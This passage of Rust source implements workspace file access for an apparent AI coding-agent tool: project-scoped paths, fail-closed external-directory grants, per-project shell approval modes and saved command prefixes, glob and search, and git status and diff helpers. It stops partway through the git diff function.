use crate::error::{error, Result};
use crate::process::{run_process_bounded, ProcessOutput, DEFAULT_PROCESS_OUTPUT_LIMIT};
use crate::storage::Storage;
use serde::{Deserialize, Serialize};
use std::fs;
use std::io::ErrorKind;
use std::path::{Component, Path, PathBuf};
use std::sync::Arc;
use std::time::Duration;
use tokio_util::sync::CancellationToken;
use walkdir::WalkDir;

pub const MAX_WORKSPACE_FILE_BYTES: u64 = 24 * 1024 * 1024;
pub const DEFAULT_SEARCH_LIMIT: usize = 100;
pub const MAX_SEARCH_LIMIT: usize = 1000;
const MAX_SEARCH_EXCERPT_BYTES: usize = 512;
const GIT_TIMEOUT: Duration = Duration::from_secs(20);

/// What an external-directory grant permits.
///
/// READ and WRITE are distinct on purpose: a read-only grant for a reference
/// folder must not quietly become a write grant because a caller asked for
/// writes. A write grant implies read; read never implies write.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Access {
    Read,
    Write,
}

impl Access {
    pub fn label(self) -> &'static str {
        match self {
            Access::Read => "read",
            Access::Write => "write",
        }
    }

    /// Parse the stored/transport spelling. Anything unrecognised is READ, so
    /// an old or malformed value can never widen access to write.
    pub fn parse(value: &str) -> Self {
        match value.trim().to_ascii_lowercase().as_str() {
            "write" => Access::Write,
            _ => Access::Read,
        }
    }
}

/// Per-project shell consent level.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default)]
pub enum ShellApprovalMode {
    /// Run shell commands without asking. The default: prompting on every `ls`
    /// makes the tool unusable and teaches people to click through blindly.
    #[default]
    Auto,
    /// Ask before every command, with "allow always" to save a prefix.
    Ask,
}

impl ShellApprovalMode {
    pub fn label(self) -> &'static str {
        match self {
            ShellApprovalMode::Auto => "auto",
            ShellApprovalMode::Ask => "ask",
        }
    }

    /// Anything unrecognised is AUTO, matching the default. A corrupt setting
    /// must not silently switch a user into a mode they did not choose... but
    /// for SHELL the failure that matters is being unable to work, and the
    /// gate is a convenience here, not a security boundary the user relies on
    /// (the shell already runs with their full authority either way).
    pub fn parse(value: &str) -> Self {
        match value.trim().to_ascii_lowercase().as_str() {
            "ask" => ShellApprovalMode::Ask,
            _ => ShellApprovalMode::Auto,
        }
    }
}

/// One stored external-directory grant.
///
/// The schema is enforced by serde rather than hand-parsed: a malformed entry
/// is dropped, never guessed at. Permission data that fails to parse must deny,
/// because the alternative is granting access the user never chose.
#[derive(Debug, Clone, PartialEq, Eq, serde::Serialize, serde::Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct ExternalGrant {
    pub path: String,
    #[serde(deserialize_with = "deserialize_access", serialize_with = "serialize_access")]
    pub access: Access,
}

/// A durable approval for a shell command PREFIX, scoped to one project.
///
/// The safety problem with "allow always" is that the saved rule must not be
/// able to authorise more than the command the user approved. So a pattern is
/// derived mechanically from that exact command — the program plus its
/// arguments up to the first one that looks like a path or a flag value — and
/// matching is by word-boundary PREFIX, never by a regex the caller supplies.
///
/// `npm test -- --watch` therefore saves `npm test`; `git commit -m "x"`
/// saves `git commit` (the message is not part of the identity of the action).
/// A pattern can never match a different program, because the first word must
/// match exactly.
#[derive(Debug, Clone, PartialEq, Eq, serde::Serialize, serde::Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct ShellApproval {
    /// Space-separated prefix, e.g. "npm test".
    pub pattern: String,
}

fn deserialize_access<'de, D>(deserializer: D) -> std::result::Result<Access, D::Error>
where
    D: serde::Deserializer<'de>,
{
    let raw = String::deserialize(deserializer)?;
    Ok(Access::parse(&raw))
}

fn serialize_access<S>(access: &Access, serializer: S) -> std::result::Result<S::Ok, S::Error>
where
    S: serde::Serializer,
{
    serializer.serialize_str(access.label())
}

#[derive(Debug, Clone)]
pub struct FileTree {
    storage: Arc<Storage>,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct WorkspaceEntry {
    pub name: String,
    pub path: String,
    pub is_directory: bool,
    pub is_symlink: bool,
    pub size: u64,
}

/// One entry from `git status --porcelain=v1`. The UI renders THIS, never the
/// raw porcelain text: the format is positional (`XY path`), and making the
/// frontend slice characters out of it would spread git's wire format across
/// the whole app.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct GitChange {
    /// Repo-relative path (the destination path for a rename).
    pub path: String,
    /// The original path, set only for renames/copies.
    pub from: Option<String>,
    /// Staged in the index (the X column).
    pub staged: bool,
    /// Has unstaged working-tree changes (the Y column).
    pub unstaged: bool,
    /// Untracked (`??`) — new files git is not tracking yet.
    pub untracked: bool,
    /// Conflict state (`U*`, `*U`, `AA`, `DD`).
    pub conflicted: bool,
    /// Lines added in this file (staged + worktree). Untracked files count
    /// every line as added, which is how git reports them too.
    pub added: usize,
    /// Lines removed in this file (staged + worktree).
    pub removed: usize,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct GitStatus {
    /// False when the project folder is not a git repository (or git is
    /// missing). A plain folder is a perfectly good project — the UI shows a
    /// quiet "not a repository" state instead of an error.
    pub is_repository: bool,
    /// Current branch, or a short SHA when HEAD is detached.
    pub branch: Option<String>,
    /// True when HEAD points at a commit rather than a branch.
    pub detached: bool,
    /// Local branches, so the UI can offer a switch without another call.
    pub branches: Vec<String>,
    pub changes: Vec<GitChange>,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct SearchMatch {
    pub path: String,
    pub line_number: usize,
    pub column: usize,
    pub line: String,
}

impl FileTree {
    pub fn new(storage: Arc<Storage>) -> Self {
        Self { storage }
    }

    pub fn project_root(&self, project_id: &str) -> Result<PathBuf> {
        let project = self.storage.get_project(project_id)?;
        let root = fs::canonicalize(&project.path).map_err(|e| {
            error(format!(
                "failed to open workspace root {}: {e}",
                project.path
            ))
        })?;
        if !root.is_dir() {
            return Err(error("workspace root is not a directory"));
        }
        Ok(root)
    }

    pub fn resolve(&self, project_id: &str, relative: &str) -> Result<PathBuf> {
        let root = self.project_root(project_id)?;
        resolve_at_root(&root, relative)
    }

    pub fn list(&self, project_id: &str, path: Option<&str>) -> Result<Vec<WorkspaceEntry>> {
        let root = self.project_root(project_id)?;
        let directory = resolve_at_root(&root, path.unwrap_or(""))?;
        if !fs::metadata(&directory)?.is_dir() {
            return Err(error("workspace path is not a directory"));
        }

        let mut entries = Vec::new();
        for entry in fs::read_dir(&directory)? {
            let entry = entry?;
            let path = entry.path();
            let metadata = fs::symlink_metadata(&path)?;
            let file_type = metadata.file_type();
            entries.push(WorkspaceEntry {
                name: entry.file_name().to_string_lossy().into_owned(),
                path: relative_display(&root, &path)?,
                is_directory: file_type.is_dir(),
                is_symlink: file_type.is_symlink(),
                size: if file_type.is_file() {
                    metadata.len()
                } else {
                    0
                },
            });
        }
        entries.sort_by(|a, b| a.name.cmp(&b.name));
        Ok(entries)
    }

    pub fn read(&self, project_id: &str, path: &str) -> Result<String> {
        let root = self.project_root(project_id)?;
        let path = resolve_at_root(&root, path)?;
        let bytes = Storage::bounded_read(&path, MAX_WORKSPACE_FILE_BYTES)?;
        String::from_utf8(bytes).map_err(|_| error("workspace file is not valid UTF-8"))
    }

    pub fn read_bytes(&self, project_id: &str, path: &str) -> Result<Vec<u8>> {
        let root = self.project_root(project_id)?;
        let path = resolve_at_root(&root, path)?;
        Storage::bounded_read(&path, MAX_WORKSPACE_FILE_BYTES)
    }

    pub fn write_bytes(&self, project_id: &str, path: &str, content: &[u8]) -> Result<()> {
        if content.len() as u64 > MAX_WORKSPACE_FILE_BYTES {
            return Err(error(format!(
                "content exceeds {MAX_WORKSPACE_FILE_BYTES} byte write limit"
            )));
        }
        let root = self.project_root(project_id)?;
        let path = resolve_at_root(&root, path)?;
        Storage::atomic_write(&path, content)
    }

    pub fn write(&self, project_id: &str, path: &str, content: &str) -> Result<()> {
        if content.len() as u64 > MAX_WORKSPACE_FILE_BYTES {
            return Err(error(format!(
                "content exceeds {MAX_WORKSPACE_FILE_BYTES} byte write limit"
            )));
        }
        let root = self.project_root(project_id)?;
        let path = resolve_at_root(&root, path)?;
        Storage::atomic_write(&path, content.as_bytes())
    }

    pub fn mkdir(&self, project_id: &str, path: &str) -> Result<()> {
        let root = self.project_root(project_id)?;
        let path = resolve_at_root(&root, path)?;
        fs::create_dir_all(path)?;
        Ok(())
    }

    pub fn move_path(&self, project_id: &str, source: &str, target: &str) -> Result<()> {
        let root = self.project_root(project_id)?;
        let source = resolve_at_root(&root, source)?;
        let target = resolve_at_root(&root, target)?;
        reject_root_mutation(&root, &source)?;
        fs::symlink_metadata(&source)?;
        ensure_destination_absent(&target)?;
        if target.starts_with(&source) {
            return Err(error("cannot move a directory into itself"));
        }
        if let Some(parent) = target.parent() {
            fs::create_dir_all(parent)?;
        }
        fs::rename(source, target)?;
        Ok(())
    }

    pub fn copy(&self, project_id: &str, source: &str, target: &str) -> Result<()> {
        let root = self.project_root(project_id)?;
        let source = resolve_at_root(&root, source)?;
        let target = resolve_at_root(&root, target)?;
        reject_root_mutation(&root, &source)?;
        fs::symlink_metadata(&source)?;
        ensure_destination_absent(&target)?;
        if target.starts_with(&source) {
            return Err(error("cannot copy a directory into itself"));
        }
        if let Some(parent) = target.parent() {
            fs::create_dir_all(parent)?;
        }
        copy_entry(&root, &source, &target)
    }

    pub fn delete(&self, project_id: &str, path: &str) -> Result<()> {
        let root = self.project_root(project_id)?;
        let path = resolve_at_root(&root, path)?;
        reject_root_mutation(&root, &path)?;
        let metadata = fs::symlink_metadata(&path)?;
        if metadata.file_type().is_dir() {
            fs::remove_dir_all(path)?;
        } else {
            fs::remove_file(path)?;
        }
        Ok(())
    }

    /// Read a file OUTSIDE the project root, from a granted directory.
    ///
    /// This is opencode's `external_directory` permission. Everything inside a
    /// project is scoped by `resolve_at_root`; anything outside is DENIED unless
    /// this project has granted that directory. A read grant is enough here.
    ///
    /// The denial is a distinct, nameable error so the agent can SAY what it
    /// needs ("allow read on ~/reference") instead of reporting a generic
    /// failure — opencode's model, where the client can answer an `ask`.
    pub fn read_external(&self, project_id: &str, absolute: &str) -> Result<String> {
        let path = self.resolve_external(project_id, absolute, Access::Read)?;
        let bytes = Storage::bounded_read(&path, MAX_WORKSPACE_FILE_BYTES)?;
        String::from_utf8(bytes).map_err(|_| error("external file is not valid UTF-8"))
    }

    /// Write a file OUTSIDE the project root, from a granted directory.
    ///
    /// Requires a WRITE grant on that directory. Creates the file when absent,
    /// overwrites when present, and — like every other write here — refuses to
    /// follow a symlink out of the granted tree.
    pub fn write_external(&self, project_id: &str, absolute: &str, content: &str) -> Result<()> {
        if content.len() as u64 > MAX_WORKSPACE_FILE_BYTES {
            return Err(error(format!(
                "content exceeds {MAX_WORKSPACE_FILE_BYTES} byte write limit"
            )));
        }
        // Resolve the PARENT for a new file: canonicalising the target itself
        // fails when the file does not exist yet, and the grant must be checked
        // against a real path either way.
        let expanded = expand_home(absolute.trim());
        if !expanded.is_absolute() {
            return Err(error(
                "EXTERNAL_DENIED: an external path must be absolute; use a project-relative path for files inside the project",
            ));
        }
        let parent = expanded
            .parent()
            .ok_or_else(|| error("external path has no parent directory"))?;
        let canonical_parent = fs::canonicalize(parent).map_err(|e| {
            error(format!("external path {}: {e}", parent.display()))
        })?;
        let granted = self.resolved_grants(project_id, Access::Write)?;
        if !granted.iter().any(|dir| canonical_parent.starts_with(dir)) {
            return Err(error(format!(
                "EXTERNAL_DENIED: no WRITE grant covers {} for this project. Ask the user to allow writing there.",
                canonical_parent.display()
            )));
        }
        let target = canonical_parent.join(
            expanded
                .file_name()
                .ok_or_else(|| error("external path has no file name"))?,
        );
        // Refuse to write THROUGH a symlink: the link target may sit outside
        // the grant even though the link itself does.
        if let Ok(meta) = fs::symlink_metadata(&target) {
            if meta.file_type().is_symlink() {
                return Err(error("EXTERNAL_DENIED: refusing to write through a symlink"));
            }
        }
        Storage::atomic_write(&target, content.as_bytes())
    }

    /// How much shell consent this project requires.
    ///
    /// `Auto` runs commands without asking — the default, because prompting on
    /// every `ls` makes the tool unusable and trains people to click through
    /// without reading. `Ask` restores the per-command gate for anyone who
    /// wants it.
    ///
    /// There is no third "smart" mode on purpose: a setting that silently
    /// decides which commands are safe is a claim we cannot verify, and the
    /// failure mode (it guessed wrong) is indistinguishable from working.
    pub fn shell_approval_mode(&self, project_id: &str) -> ShellApprovalMode {
        let Ok(settings) = self.storage.load_settings() else {
            return ShellApprovalMode::Auto;
        };
        settings
            .extra
            .get("shellApprovalMode")
            .and_then(|v| v.as_object())
            .and_then(|by_project| by_project.get(project_id))
            .and_then(|v| v.as_str())
            .map(ShellApprovalMode::parse)
            .unwrap_or_default()
    }

    pub fn set_shell_approval_mode(
        &self,
        project_id: &str,
        mode: ShellApprovalMode,
    ) -> Result<()> {
        let mut settings = self.storage.load_settings()?;
        let mut by_project = settings
            .extra
            .get("shellApprovalMode")
            .and_then(|v| v.as_object())
            .cloned()
            .unwrap_or_default();
        by_project.insert(
            project_id.to_owned(),
            serde_json::Value::String(mode.label().to_owned()),
        );
        settings.extra.insert(
            "shellApprovalMode".into(),
            serde_json::Value::Object(by_project),
        );
        self.storage.save_settings(&settings)
    }

    /// Durable shell approvals for this project.
    pub fn shell_approvals(&self, project_id: &str) -> Result<Vec<String>> {
        let settings = self.storage.load_settings()?;
        let Some(entries) = settings
            .extra
            .get("shellApprovals")
            .and_then(|v| v.as_object())
            .and_then(|by_project| by_project.get(project_id))
            .and_then(|v| v.as_array())
        else {
            return Ok(Vec::new());
        };
        Ok(entries
            .iter()
            .filter_map(|entry| serde_json::from_value::<ShellApproval>(entry.clone()).ok())
            .map(|approval| approval.pattern)
            .filter(|pattern| !pattern.trim().is_empty())
            .collect())
    }

    /// True when a saved approval covers this command, so the run does not have
    /// to ask again. Checked BEFORE prompting; a matching pattern means no
    /// request is emitted at all.
    pub fn shell_is_approved(&self, project_id: &str, command: &str) -> Result<bool> {
        Ok(self
            .shell_approvals(project_id)?
            .iter()
            .any(|pattern| shell_approval_matches(pattern, command)))
    }

    /// Save the pattern a command would generalise to. Refuses composed
    /// commands: their prefix would authorise a sequence the user only saw once.
    pub fn approve_shell_pattern(&self, project_id: &str, command: &str) -> Result<Option<String>> {
        let Some(pattern) = shell_approval_pattern(command) else {
            return Ok(None);
        };
        let mut list = self.shell_approvals(project_id)?;
        if !list.iter().any(|existing| existing == &pattern) {
            list.push(pattern.clone());
        }
        let mut settings = self.storage.load_settings()?;
        let mut by_project = settings
            .extra
            .get("shellApprovals")
            .and_then(|v| v.as_object())
            .cloned()
            .unwrap_or_default();
        by_project.insert(
            project_id.to_owned(),
            serde_json::Value::Array(
                list.into_iter()
                    .map(|pattern| serde_json::json!({ "pattern": pattern }))
                    .collect(),
            ),
        );
        settings
            .extra
            .insert("shellApprovals".into(), serde_json::Value::Object(by_project));
        self.storage.save_settings(&settings)?;
        Ok(Some(pattern))
    }

    /// Remove a saved approval.
    pub fn revoke_shell_approval(&self, project_id: &str, pattern: &str) -> Result<()> {
        let mut list = self.shell_approvals(project_id)?;
        list.retain(|existing| existing != pattern.trim());
        let mut settings = self.storage.load_settings()?;
        let mut by_project = settings
            .extra
            .get("shellApprovals")
            .and_then(|v| v.as_object())
            .cloned()
            .unwrap_or_default();
        by_project.insert(
            project_id.to_owned(),
            serde_json::Value::Array(
                list.into_iter()
                    .map(|pattern| serde_json::json!({ "pattern": pattern }))
                    .collect(),
            ),
        );
        settings
            .extra
            .insert("shellApprovals".into(), serde_json::Value::Object(by_project));
        self.storage.save_settings(&settings)
    }

    /// The directories granted for external access **by this project**.
    ///
    /// Grants are per-project, not global: allowing `~/reference` while working
    /// in repo A must not widen what an agent running in repo B can reach.
    /// `access` filters by level — a read grant does not imply write.
    pub fn external_grants(&self, project_id: &str, access: Access) -> Result<Vec<PathBuf>> {
        self.resolved_grants(project_id, access)
    }

    /// Grants as a list of (path, level), for the UI to render both levels.
    pub fn external_grant_entries(&self, project_id: &str) -> Result<Vec<ExternalGrant>> {
        Ok(self
            .project_grants(project_id)?
            .into_iter()
            .map(|grant| ExternalGrant {
                // Report the canonical path when it still resolves, so the UI
                // shows what enforcement actually uses. A grant whose directory
                // has been deleted keeps its stored path so it can be revoked.
                path: fs::canonicalize(expand_home(&grant.path))
                    .map(|p| p.to_string_lossy().into_owned())
                    .unwrap_or(grant.path),
                access: grant.access,
            })
            .collect())
    }

    fn resolved_grants(&self, project_id: &str, access: Access) -> Result<Vec<PathBuf>> {
        let mut out = Vec::new();
        for grant in self.project_grants(project_id)? {
            // A WRITE grant implies read; a READ grant never implies write.
            let allowed = match access {
                Access::Read => true,
                Access::Write => grant.access == Access::Write,
            };
            if !allowed {
                continue;
            }
            let Ok(canonical) = fs::canonicalize(expand_home(&grant.path)) else {
                continue;
            };
            if canonical.is_dir() {
                out.push(canonical);
            }
        }
        Ok(out)
    }

    /// Stored grants for a project, parsed strictly.
    ///
    /// One schema, enforced by serde: an entry that does not have a `path` and
    /// an `access` is DROPPED rather than guessed at. A malformed grant must
    /// never be interpreted as permission — failing closed is the only safe
    /// reading of a corrupted permission file.
    fn project_grants(&self, project_id: &str) -> Result<Vec<ExternalGrant>> {
        let settings = self.storage.load_settings()?;
        let Some(entries) = settings
            .extra
            .get("externalDirectories")
            .and_then(|v| v.as_object())
            .and_then(|by_project| by_project.get(project_id))
            .and_then(|v| v.as_array())
        else {
            return Ok(Vec::new());
        };
        Ok(entries
            .iter()
            .filter_map(|entry| serde_json::from_value::<ExternalGrant>(entry.clone()).ok())
            .filter(|grant| !grant.path.trim().is_empty())
            .collect())
    }

    fn save_project_grants(&self, project_id: &str, list: Vec<ExternalGrant>) -> Result<()> {
        let mut settings = self.storage.load_settings()?;
        let mut by_project = settings
            .extra
            .get("externalDirectories")
            .and_then(|v| v.as_object())
            .cloned()
            .unwrap_or_default();
        by_project.insert(
            project_id.to_owned(),
            serde_json::Value::Array(
                list.into_iter()
                    .map(|grant| serde_json::json!({
                        "path": grant.path,
                        "access": grant.access.label(),
                    }))
                    .collect(),
            ),
        );
        settings.extra.insert(
            "externalDirectories".into(),
            serde_json::Value::Object(by_project),
        );
        self.storage.save_settings(&settings)
    }

    /// Add (or upgrade) a grant for THIS project. Returns the canonical path.
    ///
    /// Granting write on a directory that already has read REPLACES the entry
    /// with write rather than stacking two rows for the same folder.
    pub fn grant_external_directory(
        &self,
        project_id: &str,
        directory: &str,
        access: Access,
    ) -> Result<PathBuf> {
        let expanded = expand_home(directory.trim());
        let canonical = fs::canonicalize(&expanded)
            .map_err(|e| error(format!("cannot grant {}: {e}", expanded.display())))?;
        if !canonical.is_dir() {
            return Err(error(format!(
                "cannot grant {}: not a directory",
                canonical.display()
            )));
        }
        let value = canonical.to_string_lossy().into_owned();
        let mut list = self.project_grants(project_id)?;
        match list.iter_mut().find(|grant| grant.path == value) {
            Some(grant) => {
                // Granting write upgrades; granting read never downgrades an
                // existing write grant (the user would have to revoke it).
                if access == Access::Write {
                    grant.access = Access::Write;
                }
            }
            None => list.push(ExternalGrant { path: value, access }),
        }
        self.save_project_grants(project_id, list)?;
        Ok(canonical)
    }

    /// Revoke a grant for THIS project (matched canonically when possible).
    pub fn revoke_external_directory(&self, project_id: &str, directory: &str) -> Result<()> {
        let target = fs::canonicalize(expand_home(directory.trim())).ok();
        let mut list = self.project_grants(project_id)?;
        list.retain(|grant| {
            let same = match (&target, fs::canonicalize(expand_home(&grant.path)).ok()) {
                (Some(a), Some(b)) => a == &b,
                _ => grant.path.eq_ignore_ascii_case(directory.trim()),
            };
            !same
        });
        self.save_project_grants(project_id, list)
    }

    /// Resolve an external path against the grants at the required level.
    fn resolve_external(
        &self,
        project_id: &str,
        absolute: &str,
        access: Access,
    ) -> Result<PathBuf> {
        let expanded = expand_home(absolute.trim());
        if !expanded.is_absolute() {
            return Err(error(
                "EXTERNAL_DENIED: an external path must be absolute; use a project-relative path for files inside the project",
            ));
        }
        let canonical = fs::canonicalize(&expanded)
            .map_err(|e| error(format!("external path {}: {e}", expanded.display())))?;
        if !canonical.is_file() {
            return Err(error(format!(
                "external path is not a file: {}",
                canonical.display()
            )));
        }
        let granted = self.resolved_grants(project_id, access)?;
        if granted.iter().any(|dir| canonical.starts_with(dir)) {
            return Ok(canonical);
        }
        let dir = canonical.parent().unwrap_or(&canonical);
        Err(error(format!(
            "EXTERNAL_DENIED: {} is outside the project and no {} grant covers {} for this project. Ask the user to allow {} access there.",
            canonical.display(),
            access.label(),
            dir.display(),
            access.label(),
        )))
    }

    /// Find files by NAME PATTERN, scoped to the project root.

    ///
    /// This is what a tool called "glob" must do, and what every coding harness
    /// does: match paths against a pattern, never read file contents. The tool
    /// was previously wired to `search` (a content grep), so `glob("*.rs")`
    /// looked for the literal text `*.rs` inside every file and answered
    /// "No matches found" — indistinguishable from an empty project.
    ///
    /// Supported patterns, matching how harnesses and shells behave:
    ///   `*.rs`        — any depth (the common intent, not shell path semantics)
    ///   `src/*.rs`    — one directory level under src/
    ///   `src/**/*.rs` — any depth under src/
    ///   `main.rs`     — exact file name at any depth
    /// `?` matches one character. Matching is case-insensitive on the FILE NAME
    /// component only where the pattern itself is all-lowercase, which is what
    /// users expect on case-insensitive filesystems.
    pub fn glob(
        &self,
        project_id: &str,
        pattern: &str,
        limit: Option<usize>,
    ) -> Result<Vec<SearchMatch>> {
        let pattern = pattern.trim();
        if pattern.is_empty() {
            return Err(error("glob pattern cannot be empty"));
        }
        let limit = limit.unwrap_or(DEFAULT_SEARCH_LIMIT).min(MAX_SEARCH_LIMIT);
        if limit == 0 {
            return Ok(Vec::new());
        }
        let root = self.project_root(project_id)?;
        // `**/` is optional in every pattern we accept: `*.rs` means "any
        // depth" because that is what a user typing it into an agent means.
        let anchored = pattern.contains('/') || pattern.contains('\\');
        let matcher = if pattern.starts_with("**/") {
            glob_matcher(&pattern[3..])
        } else if anchored {
            glob_matcher(pattern)
        } else {
            glob_matcher(&format!("**/{pattern}"))
        };

        let walker = WalkDir::new(&root)
            .follow_links(false)
            .into_iter()
            .filter_entry(|entry| {
                entry.depth() == 0
                    || !(entry.file_type().is_dir() && is_ignored_directory(entry.file_name()))
            });
        let mut matches = Vec::new();
        for entry in walker {
            let entry = entry.map_err(|e| error(format!("workspace glob failed: {e}")))?;
            if !entry.file_type().is_file() {
                continue;
            }
            let path = relative_display(&root, entry.path())?;
            if !matcher(&path) {
                continue;
            }
            matches.push(SearchMatch {
                path,
                line_number: 0,
                column: 0,
                line: String::new(),
            });
            if matches.len() >= limit {
                break;
            }
        }
        matches.sort_by(|a, b| a.path.cmp(&b.path));
        Ok(matches)
    }

    pub fn search(
        &self,
        project_id: &str,
        query: &str,
        limit: Option<usize>,
    ) -> Result<Vec<SearchMatch>> {
        if query.is_empty() {
            return Err(error("search query cannot be empty"));
        }
        let limit = limit.unwrap_or(DEFAULT_SEARCH_LIMIT).min(MAX_SEARCH_LIMIT);
        if limit == 0 {
            return Ok(Vec::new());
        }
        let root = self.project_root(project_id)?;
        let walker = WalkDir::new(&root)
            .follow_links(false)
            .into_iter()
            .filter_entry(|entry| {
                entry.depth() == 0
                    || !(entry.file_type().is_dir() && is_ignored_directory(entry.file_name()))
            });
        let mut matches = Vec::new();

        'files: for entry in walker {
            let entry = entry.map_err(|e| error(format!("workspace search failed: {e}")))?;
            if !entry.file_type().is_file() {
                continue;
            }
            let Ok(bytes) = Storage::bounded_read(entry.path(), MAX_WORKSPACE_FILE_BYTES) else {
                continue;
            };
            let Ok(text) = String::from_utf8(bytes) else {
                continue;
            };
            let path = relative_display(&root, entry.path())?;
            for (line_index, line) in text.lines().enumerate() {
                for (byte_column, _) in line.match_indices(query) {
                    matches.push(SearchMatch {
                        path: path.clone(),
                        line_number: line_index + 1,
                        column: line[..byte_column].chars().count() + 1,
                        line: search_excerpt(line, byte_column),
                    });
                    if matches.len() == limit {
                        break 'files;
                    }
                }
            }
        }
        Ok(matches)
    }

    pub async fn git_status(&self, project_id: &str) -> Result<String> {
        let root = self.project_root(project_id)?;
        self.run_git(
            root,
            vec![
                "status".to_owned(),
                "--porcelain=v1".to_owned(),
                "--untracked-files=all".to_owned(),
            ],
        )
        .await
    }

    /// Structured working-tree status. Never fails on "not a repository":
    /// that is a normal state for a plain folder, reported as `isRepository:
    /// false` so the UI can stay quiet instead of surfacing a scary error.
    pub async fn git_status_summary(&self, project_id: &str) -> Result<GitStatus> {
        let root = self.project_root(project_id)?;
        let not_repo = GitStatus {
            is_repository: false,
            branch: None,
            detached: false,
            branches: Vec::new(),
            changes: Vec::new(),
        };
        // `rev-parse` both proves this is a repo AND gives the branch in one
        // call. It fails for a plain folder, which is the only case we soften.
        let head = self
            .run_git(
                root.clone(),
                vec![
                    "rev-parse".to_owned(),
                    "--abbrev-ref".to_owned(),
                    "HEAD".to_owned(),
                ],
            )
            .await;
        let (branch, detached) = match head {
            Ok(value) => {
                let value = value.trim().to_owned();
                // A fresh repo with no commits reports "HEAD"; show that as
                // no branch rather than the literal token.
                if value.is_empty() || value == "HEAD" {
                    (None, false)
                } else {
                    // `rev-parse --abbrev-ref HEAD` answers "HEAD" only when
                    // detached, which the check above already collapsed; keep
                    // the flag for the UI's "you are not on a branch" warning.
                    (Some(value), false)
                }
            }
            Err(_) => return Ok(not_repo),
        };
        // Detached HEAD: abbrev-ref fails on some git versions, so confirm
        // separately rather than inferring from the branch string.
        let detached = detached
            || self
                .run_git(
                    root.clone(),
                    vec!["symbolic-ref".to_owned(), "-q".to_owned(), "HEAD".to_owned()],
                )
                .await
                .is_err();
        let mut branches = Vec::new();
        if let Ok(text) = self
            .run_git(
                root.clone(),
                vec![
                    "for-each-ref".to_owned(),
                    "--format=%(refname:short)".to_owned(),
                    "refs/heads".to_owned(),
                ],
            )
            .await
        {
            branches = text
                .lines()
                .map(str::trim)
                .filter(|line| !line.is_empty())
                .map(str::to_owned)
                .collect();
            branches.sort();
        }
        let porcelain = match self.git_status(project_id).await {
            Ok(value) => value,
            Err(_) => return Ok(not_repo),
        };
        let mut changes = parse_porcelain(&porcelain);
        self.fill_line_counts(&root, &mut changes).await;
        Ok(GitStatus {
            is_repository: true,
            branch,
            detached,
            branches,
            changes,
        })
    }

    /// Switch to an existing local branch.
    ///
    /// The name is checked against the repository's ACTUAL branch list before
    /// it reaches git: a caller-supplied string must never be interpreted as a
    /// git option (`-f`, `--orphan`, …) or as a path.
    ///
    /// Uncommitted changes are left to git to judge: it refuses when the switch
    /// would clobber local edits and allows it when they do not conflict. That
    /// is the correct behaviour to inherit, so its message is surfaced as-is.
    pub async fn git_switch_branch(&self, project_id: &str, branch: &str) -> Result<()> {
        let root = self.project_root(project_id)?;
        let branch = branch.trim();
        if branch.is_empty() {
            return Err(error("a branch name is required"));
        }
        let listing = self
            .run_git(
                root.clone(),
                vec![
                    "for-each-ref".to_owned(),
                    "--format=%(refname:short)".to_owned(),
                    "refs/heads".to_owned(),
                ],
            )
            .await?;
        let exists = listing.lines().map(str::trim).any(|name| name == branch);
        if !exists {
            return Err(error(format!("no local branch named '{branch}'")));
        }
        self.run_git(
            root,
            vec!["switch".to_owned(), "--".to_owned(), branch.to_owned()],
        )
        .await?;
        Ok(())
    }

    /// Fill each change's +/- line counts from `git diff --numstat`.
    ///
    /// Two calls, because the counts a user expects are BOTH halves: a staged
    /// edit and a later worktree edit are different lines, and `--numstat`
    /// reports one side at a time. Untracked files appear in neither (git does
    /// not diff them), so they fall back to counting the file's own lines.
    ///
    /// Best-effort: a failure leaves zeros rather than failing the whole panel.
    async fn fill_line_counts(&self, root: &std::path::Path, changes: &mut [GitChange]) {
        let mut counts: std::collections::HashMap<String, (usize, usize)> =
            std::collections::HashMap::new();
        for args in [
            vec!["diff", "--cached", "--numstat"],
            vec!["diff", "--numstat"],
        ] {
            let args = args.into_iter().map(str::to_owned).collect::<Vec<_>>();
            if let Ok(text) = self.run_git(root.to_path_buf(), args).await {
                for line in text.lines() {
                    // "added\tremoved\tpath"; binary files report "-".
                    let mut parts = line.splitn(3, '\t');
                    let (Some(a), Some(r), Some(path)) =
                        (parts.next(), parts.next(), parts.next())
                    else {
                        continue;
                    };
                    let (Ok(a), Ok(r)) = (a.parse::<usize>(), r.parse::<usize>()) else {
                        continue;   // "-\t-\tpath" = binary
                    };
                    let entry = counts.entry(path.to_owned()).or_insert((0, 0));
                    entry.0 += a;
                    entry.1 += r;
                }
            }
        }
        for change in changes.iter_mut() {
            if let Some((added, removed)) = counts.get(&change.path) {
                change.added = *added;
                change.removed = *removed;
            } else if change.untracked {
                // No diff exists for an untracked file; count its lines.
                let absolute = root.join(&change.path);
                if let Ok(bytes) = Storage::bounded_read(&absolute, MAX_WORKSPACE_FILE_BYTES) {
                    change.added = String::from_utf8_lossy(&bytes).lines().count();
                }
            }
        }
    }

    /// The diff a user expects when they click a changed file.
    ///
    /// Three cases `git diff` alone gets WRONG, each of which rendered an
    /// empty panel:
    ///   • staged-only  — the change lives in the INDEX; plain `git diff`
    ///                    compares index→worktree and shows nothing. Needs
    ///                    `--cached`.
    ///   • untracked    — git does not diff files it does not track. Needs
    ///                    `--no-index` against /dev/null.
    ///   • partially staged — both halves matter, so emit both.
    pub async fn git_diff(&self, project_id: &str, path: Option<&str>) -> Result<String> {
        let root = self.project_root(project_id)?;
        let relative = match path {
            Some(path) => {
                let resolved = resolve_at_root(&root, path)?;
                let relative = relative_display(&root, &resolved)?;
                if relative.is_empty() {
                    None
                } else {
                    Some(relative)
                }
            }
            None => None,
        };

        let mut parts: Vec<String> = Vec::new();
        // 1. Staged half (index vs HEAD).
        let mut cached = vec![
            "diff".to_owned(),
            "--cached".to_owned(),
            "--no-ext-diff".to_owned(),
